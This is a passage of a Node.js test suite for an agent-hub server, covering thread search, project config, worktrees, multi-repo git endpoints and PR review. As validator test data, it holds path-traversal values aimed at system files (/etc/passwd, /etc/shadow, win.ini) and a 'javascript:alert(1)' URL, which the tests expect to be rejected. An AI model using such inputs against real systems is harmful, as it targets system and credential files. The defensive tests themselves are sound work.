import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { EventEmitter } from 'node:events';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { promisify } from 'node:util';
import { MCP_TOOLS, renderSafeVisualHtml } from '../src/mcp-core.mjs';
import { prReviewMessage } from '../src/public/assets/pr-review.js';
import {
  discoverWorkspaceRepos,
  initProjectConfig,
  loadProjectConfig,
  resolveWorkspaceRepoPath,
  sanitizeSafeRelativePath,
} from '../src/project-config.mjs';
import { buildPortableHandoffContext } from '../src/runners/manager.mjs';
import { normalizeAgentConfig } from '../src/runners/schema.mjs';
import { createHubServer } from '../src/server.mjs';
import { createWorktree } from '../src/worktrees.mjs';

const execFileAsync = promisify(execFile);

function createTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function removeTempDir(dir) {
  try {
    fs.rmSync(dir, { recursive: true, force: true });
  } catch {
    /* ignore Windows file-handle races in temp cleanup */
  }
}

async function runGit(args, cwd) {
  return execFileAsync('git', args, {
    cwd,
    shell: false,
    windowsHide: true,
    env: {
      ...process.env,
      GIT_AUTHOR_NAME: 'Agent Hub Test',
      GIT_AUTHOR_EMAIL: 'test@agent-hub.local',
      GIT_COMMITTER_NAME: 'Agent Hub Test',
      GIT_COMMITTER_EMAIL: 'test@agent-hub.local',
    },
  });
}

async function initGitRepo(dir, files = { 'README.md': '# repo\n' }) {
  fs.mkdirSync(dir, { recursive: true });
  await runGit(['init', '-b', 'main'], dir);
  await runGit(['config', 'user.name', 'Agent Hub Test'], dir);
  await runGit(['config', 'user.email', 'test@agent-hub.local'], dir);
  for (const [rel, content] of Object.entries(files)) {
    const abs = path.join(dir, rel);
    fs.mkdirSync(path.dirname(abs), { recursive: true });
    fs.writeFileSync(abs, content, 'utf8');
  }
  await runGit(['add', '-A'], dir);
  await runGit(['commit', '-m', 'Initial commit'], dir);
}

async function waitFor(predicate, { timeoutMs = 4000, intervalMs = 20 } = {}) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const val = await predicate();
    if (val) return val;
    await new Promise((r) => setTimeout(r, intervalMs));
  }
  throw new Error(`waitFor timed out after ${timeoutMs}ms`);
}

test('Threads search and review stay inside the owner workspace and exclude hidden messages', async () => {
  const ctx = await startTestHub({ runnersEnabled: false, autoWakeEnabled: false });
  try {
    const db = ctx.hub.db;
    const get = (q = '', headers = ctx.ownerHeaders) => fetch(ctx.url + '/api/threads?' + q, { headers });
    const rows = async q => {
      const res = await get(q);
      assert.equal(res.status, 200);
      return (await res.json()).threads;
    };
    for (const headers of [ctx.teammateHeaders, ctx.scopedHeaders]) {
      assert.equal((await get('', headers)).status, 403);
    }
    assert.equal((await get('before=oops')).status, 400);
    const post = (body, extra = {}) => db.postMessage({ sender: 'human', channel: 'general', body, ...extra });
    const ws = db.createWorkspace({ name: 'Outside', id: 'outside' });
    const channel = db.ensureChannel('other', '', 'human', { workspace_id: ws.workspace.id }).name;
    const foreign = post('Foreign report', { channel });
    const a = post('Review the fix');
    const b = post('Try a second approach');
    const dead = post('Deleted root');
    post('Orphaned comment', { reply_to: dead.seq });
    db.deleteMessage(dead.seq);
    db.deleteMessage(post('Deleted answer', { reply_to: a.seq }).seq);
    post('Recheck 100% of widgets', { sender: 'claude', reply_to: a.seq, kind: 'proposal' });
    const recent = post('Stopped early', { sender: 'codex', reply_to: b.seq, meta: { managed: true, status: 'interrupted' } });
    const sealed = post('Independent answers', { to: ['claude', 'codex'], meta: { blind_compare: true } });
    const answer = post('Under seal', { sender: 'claude', reply_to: sealed.seq });
    assert.equal(answer.meta.blind_sealed, true);
    for (const q of ['Foreign', 'Deleted', 'Orphaned', 'Under']) assert.deepEqual(await rows('q=' + q), []);
    assert.deepEqual((await rows('workspace_id=outside')).map(r => r.seq), [foreign.seq]);
    assert.equal((await rows('workspace_id=outside&q=%23other'))[0].seq, foreign.seq);
    assert.deepEqual((await rows('q=%23general')).map(r => r.seq), [sealed.seq, b.seq, a.seq]);
    const [result] = await rows('q=WIDGETS');
    assert.equal(result.seq, a.seq);
    assert.equal(result.replies, 1);
    assert.equal(result.match_sender, 'claude');
    assert.equal(result.preview, 'Recheck 100% of widgets');
    assert.equal((await rows('q=%25')).length, 1);
    assert.deepEqual((await rows('filter=review')).map(r => r.seq), [b.seq, a.seq]);
    assert.deepEqual(await rows('filter=saved'), []);
    assert.deepEqual((await rows('filter=saved&id=' + foreign.id + '&id=' + b.id)).map(r => r.seq), [b.seq]);
    const page = db.listThreads({ workspace: 'default', limit: 2 });
    assert.equal(page.next, recent.seq);
    assert.deepEqual((await rows('before=' + page.next)).map(r => r.seq), [a.seq]);
    post('Resumed', { reply_to: b.seq });
    assert.deepEqual((await rows('filter=review')).map(r => r.seq), [a.seq]);
  } finally {
    await ctx.close();
  }
});

test('Threads offer direct anonymous review and reject decisions on a changed comparison', async () => {
  const ctx = await startTestHub({ runnersEnabled: false, autoWakeEnabled: false });
  try {
    const db = ctx.hub.db;
    const headers = ctx.ownerHeaders;
    const root = db.postMessage({
      sender: 'human', channel: 'general', body: 'Which fix?', meta: { compare: { agents: ['claude', 'codex'] } },
    });
    const reply = sender => db.postMessage({ sender, channel: 'general', body: 'My fix', reply_to: root.seq });
    const thread = async () => (await fetch(ctx.url + '/api/messages/' + root.seq + '/thread', { headers })).json();
    const browse = async () => (await (await fetch(ctx.url + '/api/threads', { headers })).json()).threads[0];
    const decision = comparison_revision => fetch(ctx.url + '/api/messages', {
      method: 'POST', headers, body: JSON.stringify({
        sender: 'human', channel: 'general', kind: 'decision', reply_to: root.seq, body: 'Hold', comparison_revision,
      }),
    });
    reply('claude');
    reply('claude');
    assert.equal((await browse()).answers, 1);
    const changed = reply('codex');
    assert.equal((await browse()).answers, 2);
    const first = await thread();
    assert.ok(first.comparison_revision);
    db.editMessage(changed.seq, { body: 'New approach' });
    assert.equal((await decision(first.comparison_revision)).status, 409);
    assert.equal(db.getThread(root.seq).replies.length, 3);
    const current = await thread();
    assert.ok((await decision(current.comparison_revision)).ok);
    assert.equal((await decision(current.comparison_revision)).status, 409);
    assert.equal(db.getThread(root.seq).replies.length, 4);
  } finally {
    await ctx.close();
  }
});

async function startTestHub(extraOpts = {}) {
  const ownDataDir = !extraOpts.dataDir;
  const dataDir = extraOpts.dataDir || createTempDir('ahub-v390-data-');
  const testToken = extraOpts.token || 'ahub_v390_test_token_fedcba9876543210fedcba9876543210';
  const hub = createHubServer({
    host: '127.0.0.1',
    port: 0,
    dataDir,
    rootDir: extraOpts.rootDir || fs.mkdtempSync(path.join(dataDir, 'project-')),
    token: testToken,
    writePidFile: false,
    automationsAutoStart: false,
    ...extraOpts,
  });
  const addr = await hub.listen();
  const url = addr.url;

  const loginRes = await fetch(`${url}/api/auth/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ token: testToken }),
  });
  assert.equal(loginRes.status, 200);
  const rawCookie = loginRes.headers.get('set-cookie');
  const ownerCookie = rawCookie ? rawCookie.split(';')[0] : '';
  assert.ok(ownerCookie.length > 0, 'owner session cookie must be issued');

  const ownerHeaders = { Cookie: ownerCookie, 'Content-Type': 'application/json' };
  const bearerHeaders = { Authorization: `Bearer ${testToken}`, 'Content-Type': 'application/json' };

  const scoped = hub.db.createParticipantToken({ agent_id: 'codex', label: 'v390-scoped' });
  const scopedHeaders = { Authorization: `Bearer ${scoped.token}`, 'Content-Type': 'application/json' };

  const invite = hub.db.createHumanInvite({ handle: 'alex', display_name: 'Alex', created_by: 'human' });
  const teammateHeaders = { 'X-Invite-Token': invite.raw_token, 'Content-Type': 'application/json' };

  async function mcpRpc(
    method,
    params = {},
    { headers = bearerHeaders, agent = 'claude', id = 1, protocolVersion = '2026-07-28' } = {},
  ) {
    const qs = agent ? `?agent=${encodeURIComponent(agent)}` : '';
    const res = await fetch(`${url}/mcp${qs}`, {
      method: 'POST',
      headers: {
        ...headers,
        'MCP-Protocol-Version': protocolVersion,
      },
      body: JSON.stringify({ jsonrpc: '2.0', id, method, params }),
    });
    const text = await res.text();
    let json = null;
    try {
      json = JSON.parse(text);
    } catch {
      json = null;
    }
    return { status: res.status, json, text };
  }

  return {
    hub,
    url,
    dataDir,
    ownerHeaders,
    bearerHeaders,
    scopedHeaders,
    teammateHeaders,
    mcpRpc,
    async close() {
      await hub.close();
      if (ownDataDir) removeTempDir(dataDir);
    },
  };
}

// ---------------------------------------------------------------------------
// 1. Project Config (agent-hub.json / .worktreeinclude / t3.json) & Worktree Bootstrap
// ---------------------------------------------------------------------------

test('v3.9.0 project-config: loadProjectConfig, t3.json fallback, .worktreeinclude, traversal guards, initProjectConfig & bootstrapWorktree', async () => {
  const dirA = createTempDir('ahub-v390-cfg-a-');
  const dirT3 = createTempDir('ahub-v390-cfg-t3-');
  const dirBad = createTempDir('ahub-v390-cfg-bad-');
  const repoDir = createTempDir('ahub-v390-wt-repo-');

  try {
    // 1a. Empty directory returns safe defaults
    const emptyCfg = loadProjectConfig(dirA);
    assert.equal(emptyCfg.found, false);
    assert.equal(emptyCfg.source, null);
    assert.equal(emptyCfg.defaultWorktreeMode, 'auto');
    assert.deepEqual(emptyCfg.worktree, { copyIgnored: [], sharedDirectories: [] });

    // 1b. Strict relative path validator rejects traversal, drive letters, leading slashes, null bytes, .git
    for (const bad of ['../secret', 'a/../b', '/etc/passwd', '\\Windows\\System32', 'C:\\env', 'D:foo', 'a\0b', '.git/config', '.']) {
      assert.equal(sanitizeSafeRelativePath(bad, { allowWildcards: true, allowTrailingSlash: true }), null, `must reject ${bad}`);
    }
    assert.equal(sanitizeSafeRelativePath('.env.local'), '.env.local');
    assert.equal(sanitizeSafeRelativePath('config/local.json'), 'config/local.json');

    // 1c. agent-hub.json + .worktreeinclude merge & sanitize
    fs.writeFileSync(
      path.join(dirA, 'agent-hub.json'),
      JSON.stringify({
        defaultWorktreeMode: 'worktree',
        ignoreRepositories: ['legacy', '../escape', '/abs', 'packages/old/'],
        worktree: {
          copyIgnored: ['.env.custom', '../evil', 'C:\\Windows\\win.ini', '/etc/shadow', 'config/local.json'],
          sharedDirectories: ['.cache-deps', '../outside', '/var/tmp', 'apps/web/node_modules/'],
        },
        scripts: [
          { name: 'dev', command: 'npm run dev', runOnWorktreeCreate: false, previewUrl: 'http://127.0.0.1:5173', autoOpenPreview: true },
          { name: 'bad-url', command: 'npm test', previewUrl: 'javascript:alert(1)' },
        ],
        defaultAgents: ['@Claude', 'codex', 'bad handle!'],
        rules: 'Always run tests before merging.',
      }),
      'utf8',
    );
    fs.writeFileSync(
      path.join(dirA, '.worktreeinclude'),
      [
        '# Comment line',
        '',
        '.env.secret',
        '../traversal.env',
        '/etc/passwd',
        'C:\\boot.ini',
        'nested/dev.local.json # inline comment',
        '.env.*',
      ].join('\n'),
      'utf8',
    );

    const loadedA = loadProjectConfig(dirA);
    assert.equal(loadedA.found, true);
    assert.equal(loadedA.source, 'agent-hub.json');
    assert.equal(loadedA.defaultWorktreeMode, 'worktree');
    assert.deepEqual(loadedA.ignoreRepositories, ['legacy', 'packages/old']);
    assert.deepEqual(loadedA.worktree.copyIgnored, ['.env.custom', 'config/local.json', '.env.secret', 'nested/dev.local.json', '.env.*']);
    assert.deepEqual(loadedA.worktree.sharedDirectories, ['.cache-deps', 'apps/web/node_modules']);
    assert.equal(loadedA.scripts.length, 2);
    assert.equal(loadedA.scripts[0].previewUrl, 'http://127.0.0.1:5173/');
    assert.equal(loadedA.scripts[0].autoOpenPreview, true);
    assert.equal(loadedA.scripts[1].previewUrl, '', 'javascript: previewUrl must be stripped');
    assert.deepEqual(loadedA.defaultAgents, ['claude', 'codex']);
    assert.equal(loadedA.rules, 'Always run tests before merging.');

    // 1d. t3.json fallback compatibility
    fs.writeFileSync(
      path.join(dirT3, 't3.json'),
      JSON.stringify({
        defaultThreadEnvMode: 'new-worktree',
        ignoreRepositories: ['archive/old-repo'],
        scripts: [{ name: 'setup', command: 'pnpm install', runOnWorktreeCreate: true }],
      }),
      'utf8',
    );
    const loadedT3 = loadProjectConfig(dirT3);
    assert.equal(loadedT3.found, true);
    assert.equal(loadedT3.source, 't3.json');
    assert.equal(loadedT3.defaultWorktreeMode, 'worktree');
    assert.deepEqual(loadedT3.ignoreRepositories, ['archive/old-repo']);
    assert.equal(loadedT3.scripts[0].name, 'setup');
    assert.equal(loadedT3.scripts[0].runOnWorktreeCreate, true);

    // 1e. Invalid JSON is non-fatal
    fs.writeFileSync(path.join(dirBad, 'agent-hub.json'), '{ invalid json !!!', 'utf8');
    const loadedBad = loadProjectConfig(dirBad);
    assert.equal(loadedBad.found, false);
    assert.equal(loadedBad.source, null);

    // 1f. initProjectConfig auto-detects package.json scripts, respects dryRun & 409 overwrite guard
    const initDir = createTempDir('ahub-v390-init-');
    try {
      fs.writeFileSync(
        path.join(initDir, 'package.json'),
        JSON.stringify({ name: 'sample', scripts: { dev: 'vite', test: 'node --test', lint: 'eslint .' } }),
        'utf8',
      );
      const dry = initProjectConfig(initDir, { dryRun: true });
      assert.equal(dry.ok, true);
      assert.equal(dry.dryRun, true);
      assert.equal(dry.written, false);
      assert.equal(fs.existsSync(path.join(initDir, 'agent-hub.json')), false);
      assert.deepEqual(
        dry.config.scripts.map((s) => s.name),
        ['dev', 'test', 'lint'],
      );

      const created = initProjectConfig(initDir);
      assert.equal(created.ok, true);
      assert.equal(created.written, true);
      assert.equal(fs.existsSync(path.join(initDir, 'agent-hub.json')), true);

      assert.throws(
        () => initProjectConfig(initDir),
        (err) => err?.status === 409,
        'initProjectConfig must throw 409 when file exists without overwrite',
      );

      const overwritten = initProjectConfig(initDir, { overwrite: true });
      assert.equal(overwritten.ok, true);
      assert.equal(overwritten.written, true);
    } finally {
      removeTempDir(initDir);
    }

    // 1g. bootstrapWorktree via createWorktree honors .worktreeinclude & agent-hub.json sharedDirectories
    await initGitRepo(repoDir, {
      'README.md': '# demo\n',
      '.gitignore': '.env*\nconfig/local.json\n.cache-deps/\n',
      'tracked.env': 'TRACKED=1\n',
      'agent-hub.json': JSON.stringify({
        worktree: {
          copyIgnored: ['config/local.json', 'tracked.env', '../escape.txt'],
          sharedDirectories: ['.cache-deps', '../escape-dir'],
        },
      }),
      '.worktreeinclude': '# local secrets\n.env.custom\n.env.staging\n',
    });
    fs.mkdirSync(path.join(repoDir, 'config'), { recursive: true });
    fs.writeFileSync(path.join(repoDir, 'config', 'local.json'), '{"port":4000}\n', 'utf8');
    fs.writeFileSync(path.join(repoDir, '.env.custom'), 'CUSTOM=yes\n', 'utf8');
    fs.writeFileSync(path.join(repoDir, '.env.staging'), 'STAGING=yes\n', 'utf8');
    fs.mkdirSync(path.join(repoDir, '.cache-deps'), { recursive: true });
    fs.writeFileSync(path.join(repoDir, '.cache-deps', 'marker.txt'), 'shared-dep\n', 'utf8');

    const wtRes = await createWorktree(repoDir, { agent: 'claude', slug: 'v390-boot', bootstrap: true });
    assert.equal(wtRes.ok, true);
    const wtPath = wtRes.worktree.path;

    assert.ok(wtRes.bootstrapped.copied.includes('.env.custom'));
    assert.ok(wtRes.bootstrapped.copied.includes('.env.staging'));
    assert.ok(wtRes.bootstrapped.copied.includes('config/local.json'));
    assert.ok(!wtRes.bootstrapped.copied.includes('tracked.env'), 'tracked files must never be copied');
    assert.equal(fs.readFileSync(path.join(wtPath, '.env.custom'), 'utf8'), 'CUSTOM=yes\n');
    assert.equal(fs.readFileSync(path.join(wtPath, 'config', 'local.json'), 'utf8'), '{"port":4000}\n');

    assert.ok(wtRes.bootstrapped.linked.includes('.cache-deps'), 'ignored sharedDirectories entry must be linked');
    assert.equal(fs.readFileSync(path.join(wtPath, '.cache-deps', 'marker.txt'), 'utf8'), 'shared-dep\n');

    // Worktree must remain clean in git status (root-anchored .git/info/exclude applied when needed)
    const stAfter = await runGit(['status', '--porcelain'], wtPath);
    assert.equal(stAfter.stdout.trim(), '', 'bootstrapped worktree must remain clean');

    // 1h. REST GET /api/project-config & POST /api/project-config/init (owner-only / local-owner)
    const ctx = await startTestHub({ rootDir: repoDir });
    try {
      const cfgOwner = await fetch(`${ctx.url}/api/project-config`, { headers: ctx.ownerHeaders });
      assert.equal(cfgOwner.status, 200);
      const cfgJson = await cfgOwner.json();
      assert.equal(cfgJson.ok, true);
      assert.equal(cfgJson.source, 'agent-hub.json');
      assert.ok(cfgJson.worktree.copyIgnored.includes('.env.custom'));
      assert.ok(cfgJson.worktree.sharedDirectories.includes('.cache-deps'));

      // Teammate & scoped token get 403
      const cfgTeammate = await fetch(`${ctx.url}/api/project-config`, { headers: ctx.teammateHeaders });
      assert.equal(cfgTeammate.status, 403);
      const cfgScoped = await fetch(`${ctx.url}/api/project-config`, { headers: ctx.scopedHeaders });
      assert.equal(cfgScoped.status, 403);

      // POST /api/project-config/init without overwrite returns 409 because agent-hub.json exists
      const initConflict = await fetch(`${ctx.url}/api/project-config/init`, {
        method: 'POST',
        headers: ctx.ownerHeaders,
        body: JSON.stringify({}),
      });
      assert.equal(initConflict.status, 409);

      // Teammate & non-human bearer token get 403 on init
      const initTeammate = await fetch(`${ctx.url}/api/project-config/init`, {
        method: 'POST',
        headers: ctx.teammateHeaders,
        body: JSON.stringify({ dryRun: true }),
      });
      assert.equal(initTeammate.status, 403);
      const initBearer = await fetch(`${ctx.url}/api/project-config/init`, {
        method: 'POST',
        headers: ctx.bearerHeaders,
        body: JSON.stringify({ dryRun: true }),
      });
      assert.equal(initBearer.status, 403);

      // Local owner dryRun succeeds
      const initDry = await fetch(`${ctx.url}/api/project-config/init`, {
        method: 'POST',
        headers: ctx.ownerHeaders,
        body: JSON.stringify({ dryRun: true, overwrite: true }),
      });
      assert.equal(initDry.status, 200);
      const dryJson = await initDry.json();
      assert.equal(dryJson.ok, true);
      assert.equal(dryJson.dryRun, true);
    } finally {
      await ctx.close();
    }
  } finally {
    removeTempDir(dirA);
    removeTempDir(dirT3);
    removeTempDir(dirBad);
    removeTempDir(repoDir);
  }
});

// ---------------------------------------------------------------------------
// 2. Multi-Repo Workspace Discovery & Repo-Scoped Git Endpoints
// ---------------------------------------------------------------------------

test('v3.9.0 multi-repo discovery: discoverWorkspaceRepos, ignoreRepositories, GET /api/workspaces/repos, /api/git/status?repo= & escape rejection', async () => {
  const wsRoot = createTempDir('ahub-v390-multirepo-');
  const outsideRepo = createTempDir('ahub-v390-outside-');

  try {
    await initGitRepo(path.join(wsRoot, 'api'), { 'server.mjs': 'export const ok = true;\n' });
    await initGitRepo(path.join(wsRoot, 'web'), { 'index.html': '<h1>Web</h1>\n' });
    await initGitRepo(path.join(wsRoot, 'packages', 'sdk'), { 'sdk.mjs': 'export const ver = 1;\n' });
    await initGitRepo(path.join(wsRoot, 'packages', 'legacy'), { 'old.js': 'module.exports = 0;\n' });
    await initGitRepo(outsideRepo, { 'secret.txt': 'outside\n' });

    // Non-repo folder + skipped dirs + fake secondary git worktree
    fs.mkdirSync(path.join(wsRoot, 'docs'), { recursive: true });
    fs.writeFileSync(path.join(wsRoot, 'docs', 'guide.md'), '# docs\n', 'utf8');
    fs.mkdirSync(path.join(wsRoot, 'node_modules', 'dep-repo', '.git'), { recursive: true });
    fs.mkdirSync(path.join(wsRoot, 'wt-secondary'), { recursive: true });
    fs.writeFileSync(
      path.join(wsRoot, 'wt-secondary', '.git'),
      `gitdir: ${path.join(wsRoot, 'api', '.git', 'worktrees', 'wt-secondary')}\n`,
      'utf8',
    );

    // Configure ignoreRepositories in agent-hub.json
    fs.writeFileSync(
      path.join(wsRoot, 'agent-hub.json'),
      JSON.stringify({ ignoreRepositories: ['packages/legacy'] }),
      'utf8',
    );

    // Dirty a file inside `web`
    fs.writeFileSync(path.join(wsRoot, 'web', 'index.html'), '<h1>Web v2</h1>\n', 'utf8');

    // Unit check: discoverWorkspaceRepos
    const disc = discoverWorkspaceRepos(wsRoot, { ignoreRepositories: ['packages/legacy'] });
    assert.equal(disc.multiRepo, true);
    assert.equal(disc.count, 3);
    assert.deepEqual(
      disc.repos.map((r) => r.relPath),
      ['api', 'packages/sdk', 'web'],
    );
    assert.ok(disc.repos.every((r) => !r.isRoot));

    // Unit check: resolveWorkspaceRepoPath allowlist & traversal rejection
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'web', { ignoreRepositories: ['packages/legacy'] }), path.join(fs.realpathSync(wsRoot), 'web'));
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'packages/sdk', { ignoreRepositories: ['packages/legacy'] }), path.join(fs.realpathSync(wsRoot), 'packages', 'sdk'));
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'packages-sdk', { ignoreRepositories: ['packages/legacy'] }), path.join(fs.realpathSync(wsRoot), 'packages', 'sdk'));
    assert.equal(resolveWorkspaceRepoPath(wsRoot, '../escape'), null);
    assert.equal(resolveWorkspaceRepoPath(wsRoot, outsideRepo), null);
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'packages/legacy', { ignoreRepositories: ['packages/legacy'] }), null);
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'wt-secondary'), null);
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'docs'), null);

    // HTTP E2E check
    const gh = path.join(wsRoot, 'fixture-gh.mjs');
    fs.writeFileSync(gh, `
      import path from 'node:path';
      const repo = path.basename(process.cwd());
      const args = process.argv.slice(2);
      if (args[1] === 'create') {
        if (!args.includes('--draft') || args[args.indexOf('--base')+1] !== 'next') process.exit(1);
        console.log('https://github.com/example/' + repo + '/pull/17');
      } else {
        const item = { number: 17, title: repo, state: 'OPEN', url: 'https://github.com/example/' + repo + '/pull/17' };
        console.log(JSON.stringify(args[1] === 'list' ? [item] : item));
      }
    `);
    const ctx = await startTestHub({ rootDir: wsRoot, ghBin: [process.execPath, gh] });
    try {
      const reposRes = await fetch(`${ctx.url}/api/workspaces/repos`, { headers: ctx.ownerHeaders });
      assert.equal(reposRes.status, 200);
      const reposJson = await reposRes.json();
      assert.equal(reposJson.ok, true);
      assert.equal(reposJson.multiRepo, true);
      assert.equal(reposJson.count, 3);
      const webRepo = reposJson.repos.find((r) => r.relPath === 'web');
      const apiRepo = reposJson.repos.find((r) => r.relPath === 'api');
      assert.ok(webRepo && apiRepo);
      assert.equal(webRepo.branch, 'main');
      assert.equal(webRepo.dirtyCount, 1);
      assert.equal(apiRepo.dirtyCount, 0);

      // Teammate gets 403
      const reposTeammate = await fetch(`${ctx.url}/api/workspaces/repos`, { headers: ctx.teammateHeaders });
      assert.equal(reposTeammate.status, 403);

      // GET /api/git/status?repo=web & /api/git/diff?repo=web
      const statusWeb = await fetch(`${ctx.url}/api/git/status?repo=web`, { headers: ctx.ownerHeaders });
      assert.equal(statusWeb.status, 200);
      const statusWebJson = await statusWeb.json();
      assert.equal(statusWebJson.ok, true);
      assert.equal(statusWebJson.branch, 'main');
      assert.equal(statusWebJson.repo?.relPath, 'web');
      assert.ok(statusWebJson.files.some((f) => f.path === 'index.html'));

      const diffWeb = await fetch(`${ctx.url}/api/git/diff?repo=web&scope=unstaged`, { headers: ctx.ownerHeaders });
      assert.equal(diffWeb.status, 200);
      const diffWebJson = await diffWeb.json();
      assert.equal(diffWebJson.ok, true);
      assert.equal(diffWebJson.repo?.relPath, 'web');
      assert.ok(diffWebJson.diff.includes('Web v2'));

      for (const repo of ['web', 'api']) {
        const get = async (route) => {
          const res = await fetch(`${ctx.url}/api/git/${route}?repo=${repo}`, { headers: ctx.ownerHeaders });
          assert.equal(res.status, 200);
          return res.json();
        };
        assert.equal((await get('pr')).pr.title, repo);
        assert.equal((await get('issues')).issues[0].title, repo);
        assert.equal((await get('prs')).prs[0].title, repo);
        assert.equal((await get('prs/17/feedback')).pr.title, repo);
        const create = (branch) => fetch(`${ctx.url}/api/git/pr`, {
          method: 'POST', headers: ctx.ownerHeaders,
          body: JSON.stringify({ repo, title: 'Dry run', base: 'next', draft: true, expected_branch: branch }),
        });
        assert.equal((await create('obsolete')).status, 409);
        const result = await create('main');
        assert.equal(result.status, 201);
        assert.equal((await result.json()).url, `https://github.com/example/${repo}/pull/17`);
      }

      const web = path.join(wsRoot, 'web');
      const draft = (base = '', headers = ctx.ownerHeaders) =>
        fetch(`${ctx.url}/api/git/pr/draft?repo=web&base=${encodeURIComponent(base)}`, { headers });
      assert.equal((await draft('', ctx.teammateHeaders)).status, 403);
      assert.equal((await draft()).status, 400, 'no guessing main as the default base');
      assert.equal((await draft('main')).status, 400, 'reject the current branch');
      await runGit(['checkout', '-b', 'topic'], web);
      assert.equal((await draft('main')).status, 400, 'uncommitted edits are not a PR');
      await runGit(['update-ref', 'refs/remotes/origin/main', 'HEAD'], web);
      await runGit(['symbolic-ref', 'refs/remotes/origin/HEAD', 'refs/remotes/origin/main'], web);
      await runGit(['commit', '-am', 'Restore search filters', '-m', 'Private body excluded'], web);
      const generated = await (await draft()).json();
      assert.equal(generated.title, 'Restore search filters');
      assert.equal(generated.body, '## Changes\n\n- Restore search filters');
      assert.equal(generated.source, 'origin/main');
      assert.equal(generated.base, 'main');
      assert.equal(generated.branch, 'topic');
      await runGit(['commit', '--allow-empty', '-m', 'Keep keyboard focus'], web);
      const stale = await fetch(ctx.url + '/api/git/pr', {
        method: 'POST', headers: ctx.ownerHeaders,
        body: JSON.stringify({ repo: 'web', title: generated.title, expected_branch: 'topic', expected_head: generated.head }),
      });
      assert.equal(stale.status, 409);
      assert.match((await (await draft('main')).json()).body, /Keep keyboard focus\n- Restore search filters/);

      // Escape & ignored repo rejection (403)
      for (const badRepo of ['../escape', `../${path.basename(outsideRepo)}`, 'packages/legacy', 'wt-secondary', 'docs', '/etc']) {
        const badSt = await fetch(`${ctx.url}/api/git/status?repo=${encodeURIComponent(badRepo)}`, { headers: ctx.ownerHeaders });
        assert.equal(badSt.status, 403, `status?repo=${badRepo} must be rejected with 403`);
        const badDf = await fetch(`${ctx.url}/api/git/diff?repo=${encodeURIComponent(badRepo)}`, { headers: ctx.ownerHeaders });
        assert.equal(badDf.status, 403, `diff?repo=${badRepo} must be rejected with 403`);
      }
    } finally {
      await ctx.close();
    }
  } finally {
    removeTempDir(wsRoot);
    removeTempDir(outsideRepo);
  }
});

// ---------------------------------------------------------------------------
// 3. Portable Mid-Thread Agent Handoff & Automatic Quota-Limit Failover
// ---------------------------------------------------------------------------

test('PR review sends the previewed checks and active lines, detects changes and supports partial GitHub data', async () => {
  const dir = createTempDir('ahub-pr-review-');
  const gh = path.join(dir, 'gh.mjs');
  const repo = path.join(dir, 'project');
  await initGitRepo(repo);
  const snapshot = path.join(repo, 'pr.json');
  const pr = {
    number: 21, title: 'Keyboard support @all', url: 'https://github.com/example/web/pull/21',
    headRefName: 'feature/keyboard', headRefOid: 'abc',
    statusCheckRollup: [{ name: 'navigation', conclusion: 'FAILURE' }, { name: 'unit', conclusion: 'SUCCESS' }],
    comments: [{ body: 'Discuss the docs separately', author: { login: 'lee' } }],
    reviewThreads: { pageInfo: { hasPreviousPage: true }, nodes: [
      { isResolved: true, isOutdated: false, comments: { nodes: [{ body: 'Already done' }] } },
      { isResolved: false, isOutdated: true, comments: { nodes: [{ body: 'Outdated' }] } },
      { isResolved: false, isOutdated: false, path: 'web/form.js', line: 47,
        comments: { nodes: [{ body: 'Keep focus. ``` @all @claude', author: { login: 'dev' } }] } },
    ] },
  };
  const save = () => fs.writeFileSync(snapshot, JSON.stringify(pr));
  save();
  fs.writeFileSync(gh, `
    import fs from 'node:fs';
    const raw = JSON.parse(fs.readFileSync('pr.json'));
    const args = process.argv.slice(2);
    if (args[0] === 'api' && args[1] === 'graphql' && args.includes('num=21') &&
        args.includes('repo={repo}') && args.includes('owner={owner}')) {
      if (!raw.reviewThreads) process.exit(1);
      console.log(JSON.stringify({data: {repository: {pullRequest: raw}}}));
    } else if (args[0] === 'pr' && args[1] === 'view') console.log(JSON.stringify(raw));
    else process.exit(1);
  `);
  const ctx = await startTestHub({ rootDir: repo, runnersEnabled: false, autoWakeEnabled: false, ghBin: [process.execPath, gh] });
  try {
    const base = ctx.url + '/api/git/prs/21';
    const get = async () => (await (await fetch(base + '/feedback?review=1', { headers: ctx.ownerHeaders })).json()).review;
    const review = await get();
    assert.deepEqual(review.items.map((i) => i.label), ['navigation', 'web/form.js:47', 'lee · COMMENT']);
    assert.match(review.warnings[0], /latest 50/);
    const post = (selection) => fetch(base + '/send-feedback', { method: 'POST', headers: ctx.ownerHeaders,
      body: JSON.stringify({ agent: 'codex', selection, review_id: review.id }) });
    const seq = ctx.hub.db.getLatestSeq();
    assert.equal((await post([42])).status, 400);
    assert.equal((await post([])).status, 400);
    assert.equal(ctx.hub.db.getLatestSeq(), seq);
    const result = await post([0, 1]);
    assert.equal(result.status, 201);
    const { message } = await result.json();
    assert.equal(message.body, prReviewMessage(review, [0, 1]));
    assert.match(message.body, /Keep focus/);
    assert.doesNotMatch(message.body, /Outdated|Already done|Discuss the docs/);
    assert.deepEqual(message.to, ['codex']);
    assert.ok(!message.meta.mention_all && !message.mentions.includes('claude'));
    pr.headRefOid = 'def';
    save();
    assert.equal((await post([0, 1])).status, 409);
    assert.equal(ctx.hub.db.getLatestSeq(), message.seq);
    delete pr.reviewThreads;
    save();
    const partial = await get();
    assert.equal(partial.items.length, 2);
    assert.match(partial.warnings[0], /Could not load inline/);
  } finally {
    await ctx.close();
    removeTempDir(dir);
  }
});

test('Clipboard handoff works without managed agents and filters history, hidden turns and project details', async () => {
  const ctx = await startTestHub({ runnersEnabled: false, autoWakeEnabled: false });
  try {
    const { db } = ctx.hub;
    const post = (body, reply_to = null, meta = {}) => db.postMessage({ channel: 'general', sender: 'human', body, reply_to, meta });
    const root = post('Keep this goal');
